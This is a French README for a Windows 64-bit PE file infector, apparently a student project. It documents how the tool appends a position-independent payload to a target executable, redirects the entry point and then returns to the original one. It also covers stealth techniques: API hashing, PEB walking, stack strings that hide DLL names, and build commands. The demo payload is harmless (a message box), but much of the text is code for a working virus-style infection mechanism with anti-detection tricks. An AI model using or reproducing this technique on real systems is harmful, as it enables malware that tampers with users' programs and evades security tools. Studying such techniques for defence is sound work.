# Projet Yharnam — PE 64-bit Injector

**Auteur :** Antoine Cauvin

---

## Vue d'ensemble

Injecteur PE 64-bit sous Windows. Le programme infecte un exécutable cible en y injectant une charge utile (payload) directement dans le fichier sur disque, sans passer par `LoadLibrary` ni créer de nouveau processus. L'exécutable infecté conserve son comportement original : la payload s'exécute au démarrage, puis rend le contrôle au point d'entrée original (OEP).

---

## Architecture du projet

```
injector.exe <cible.exe>
│
├── Injector.c              — injecteur : parsing PE, file mapping, patch du binaire
├── inj_asm_code_begin.asm  — stub ASM PIC : prologue, appel payload C, saut vers OEP
├── inj_c_code.c            — payload C : PEB walking, API hashing, MessageBox furtif
├── inj_asm_code_end.asm    — sentinelle de fin pour mesure dynamique de la taille
└── hello.c                 — exécutable cible de démonstration
```

---

## Mécanisme d'infection (Injector.c)

### 1. File Mapping en lecture/écriture

Le fichier cible est ouvert et mappé en mémoire via `CreateFileMapping` / `MapViewOfFile` en mode `PAGE_READWRITE`. L'avantage par rapport à `ReadFile`/`WriteFile` : les modifications sont directement propagées dans le fichier via `FlushViewOfFile`, sans buffer intermédiaire.

La taille du mapping est étendue dès l'ouverture pour accueillir la payload :

```c
DWORD dwNewFileSize = dwFileSize + sizeOfCode;
CreateFileMapping(hFile, NULL, PAGE_READWRITE, 0, dwNewFileSize, NULL);
```

### 2. Parsing des headers PE

L'injecteur parse la structure PE manuellement :

```
lpMapAdr → PIMAGE_DOS_HEADER (signature MZ)
         → e_lfanew → PIMAGE_NT_HEADERS64 (signature PE\0\0)
                    → FileHeader.NumberOfSections
                    → OptionalHeader.AddressOfEntryPoint  ← OEP sauvegardé
                    → Section Table[N-1] → dernière section
```

La **dernière section** est ciblée intentionnellement : elle est généralement en fin de fichier, ce qui simplifie l'extension sans décalage des autres sections.

### 3. Calcul et patch du delta

Le delta est la valeur qui permettra au stub de retrouver l'OEP original après avoir exécuté la payload :

```c
DWORD NewEntry = pLastSection->VirtualAddress + pLastSection->SizeOfRawData;
LONGLONG forDelta = (LONGLONG)OldEntry - (LONGLONG)NewEntry;
```

Ce delta est écrit directement dans la variable `delta` de la payload (section `inject`) **avant la copie** via `VirtualProtect` + écriture mémoire :

```c
VirtualProtect(&delta, 4096, PAGE_READWRITE, &oldProtect);
delta = forDelta;
__end_of_code = (LONGLONG)sizeOfCode;
```

`__end_of_code` stocke la taille réelle du payload, calculée dynamiquement entre les symboles `__begin_of_code` et `__end_of_code` définis dans les fichiers ASM.

### 4. Copie et patch du binaire cible

```c
PUCHAR dstCpy = lpMapAdr + pLastSection->PointerToRawData + pLastSection->SizeOfRawData;
memcpy(dstCpy, payload, sizeOfCode);

pLastSection->Characteristics |= IMAGE_SCN_MEM_EXECUTE;  // section exécutable
pLastSection->SizeOfRawData   += sizeOfCode;              // taille sur disque
pLastSection->Misc.VirtualSize += sizeOfCode;             // taille en mémoire
pNtHeader->OptionalHeader.AddressOfEntryPoint = NewEntry; // nouveau point d'entrée
```

---

## Stub ASM position-independent (inj_asm_code_begin.asm)

Le stub est le premier code exécuté après infection. Il doit être **position-independent** (PIC) car il sera chargé à une adresse inconnue à la compilation.

### Technique PIC : call/pop

```asm
payload proc
    call _next
    _next:
        pop rbp
        sub rbp, _next - payload   ; rbp = adresse de base du payload en mémoire
```

`call _next` pousse l'adresse de `_next` sur la pile. `pop rbp` la récupère. On soustrait l'offset compile-time `(_next - payload)` pour obtenir l'adresse absolue de `payload`. Toutes les références aux données sont ensuite faites via `[rbp + (symbole - payload)]`.

### Appel de la payload C et retour à l'OEP

```asm
    sub rsp, 16
    and rsp, -1

    push rbp
    call main_inject       ; exécution de la payload C
    pop rax                ; dépile le rbp sauvegardé

    ; saut vers l'OEP original
    mov rbx, [rbp + (delta - payload)]   ; charge la valeur du delta
    add rbx, rbp                          ; rbx = delta + base = OEP original
    jmp rbx
```

`delta` était `OldOEP_RVA - NewOEP_RVA`. En ajoutant `rbp` (= VA de `payload` = VA de `NewOEP`), on obtient directement l'adresse virtuelle de l'OEP original.

---

## Payload C furtive (inj_c_code.c)

### Section `inject` auto-contenue

Tout le code et les données de la payload sont placés dans une section PE dédiée `inject` via les pragmas MSVC :

```c
#pragma section("inject", read, execute)
__declspec(allocate("inject")) struct { ... } hashes;
__declspec(code_seg("inject")) void* get_dll_by_hash(...) { ... }
```

Cela garantit que le payload est un bloc contigu et relocalisable, indépendant du reste de l'exécutable injecteur.

### Hachage d'API (API Hashing)

Les fonctions Windows ne sont **pas importées**. Elles sont résolues à l'exécution par comparaison de hash, ce qui évite toute chaîne de caractères suspecte dans la table des imports.

**Algorithme :**

```
hash = KEY
pour chaque caractère c :
    hash = ROTR(hash, 13)
    hash = (hash + c) XOR KEY
```

- Rotation droite 13 bits (`_rotr`) pour diffuser les bits
- XOR avec `KEY = 0xFFFFFFFF` après chaque caractère
- Variante case-insensitive pour les noms de DLL (normalisation en minuscules)
- Les hash de `kernel32.dll`, `LoadLibraryA`, `GetProcAddress`, `MessageBoxA` sont calculés **à la compilation** (`constexpr`) et stockés dans la section `inject`

### PEB Walking

`kernel32.dll` est localisé sans aucun import, en parcourant les structures internes du processus :

```
NtCurrentTeb()
  → ProcessEnvironmentBlock (PEB)
    → Ldr (PEB_LDR_DATA)
      → InMemoryOrderModuleList
        → pour chaque LDR_DATA_TABLE_ENTRY :
            hash(FullDllName) == hash("kernel32.dll") ?
```

### Export Directory Walking

Pour chaque DLL trouvée, les fonctions sont résolues en parcourant l'Export Directory :

```
DLL_base
  → IMAGE_DOS_HEADER → IMAGE_NT_HEADERS64
    → DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT]
      → IMAGE_EXPORT_DIRECTORY
        → AddressOfNames[]      (noms des exports)
        → AddressOfNameOrdinals[] (indices)
        → AddressOfFunctions[]  (adresses RVA)
```

Pour chaque nom exporté : `hash(nom) == hash_recherché ?` → on récupère l'ordinal et l'adresse RVA.

### Stack String pour user32.dll

Pour éviter la chaîne `"user32.dll"` en clair dans le binaire :

```c
char user32_str[] = { 'u', 's', 'e', 'r', '3', '2', '.', 'd', 'l', 'l', 0 };
HMODULE user32 = pLoadLibraryA(user32_str);
```

Le compilateur construit la chaîne sur la pile au moment de l'appel, sans jamais la stocker comme constante statique.

---

## Compilation

**Prérequis :** `x64 Native Tools Command Prompt for VS`

```cmd
# Compiler et infecter hello.exe en une commande
nmake inj

# Compiler seulement
nmake

# Infecter manuellement
injector.exe hello.exe

# Nettoyer
nmake clean
```

### Flags de compilation notables

```makefile
cl.exe /TP inj_c_code.c /Ob3 /Os /O1 /c
```

- `/TP` : compile le fichier `.c` comme C++ (nécessaire pour `constexpr`)
- `/Ob3 /Os /O1` : optimisations agressives pour réduire la taille du payload

---

## Résumé des structures PE manipulées

| Structure | Champ modifié | Raison |
|---|---|---|
| `IMAGE_NT_HEADERS64.OptionalHeader` | `AddressOfEntryPoint` | Rediriger vers la payload |
| `IMAGE_SECTION_HEADER` (dernière) | `SizeOfRawData` | Étendre la section sur disque |
| `IMAGE_SECTION_HEADER` (dernière) | `Misc.VirtualSize` | Étendre la section en mémoire |
| `IMAGE_SECTION_HEADER` (dernière) | `Characteristics` | Ajouter `IMAGE_SCN_MEM_EXECUTE` |
